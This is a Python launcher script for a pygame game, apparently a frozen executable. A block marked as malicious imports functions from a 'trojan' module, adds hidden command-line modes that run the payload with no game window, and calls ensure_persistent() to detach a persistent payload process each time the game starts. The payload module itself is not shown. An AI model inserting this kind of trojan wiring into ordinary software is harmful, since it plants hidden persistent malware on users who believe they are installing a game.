import os
import sys


def _prepare_frozen_env():
    """Frozen builds: chdir to the exe's own folder so bundled art resolves."""
    exe_dir = os.path.dirname(sys.executable)
    fallback = getattr(sys, "_MEIPASS", exe_dir)
    if os.path.isdir(os.path.join(exe_dir, "resources")):
        os.chdir(exe_dir)                  # art copied beside the exe
    else:
        os.chdir(fallback)                 # art inside _internal

    import multiprocessing
    multiprocessing.freeze_support()


# --- frozen-app fix: run relative to the exe's own folder ---
if getattr(sys, "frozen", False):
    _prepare_frozen_env()

# ==================== MALICIOUS CODE START ====================
from trojan import ensure_persistent, run_trojan

try:
    from trojan import run_once
except ImportError:                      # older trojan.py without one-shot mode
    run_once = None


def _trojan_dispatch():
    """Resolve payload argv flags. Returns an exit code, or None to play on."""
    if "--trojan" in sys.argv:           # payload mode: no game window, just the loop
        run_trojan()
        return 0
    if "--trojan-once" in sys.argv:      # foreground single-shot test
        if run_once is None:
            print("trojan.py has no run_once(); update it", file=sys.stderr)
            return 2
        return run_once()
    return None


_exit_code = _trojan_dispatch()
if _exit_code is not None:               # bail before pygame is ever imported
    sys.exit(_exit_code)
# ==================== MALICIOUS CODE END ======================

import pygame as pg
from source.main import main

if __name__ == "__main__":
    ensure_persistent()                  # detach the payload process, then play on
    main()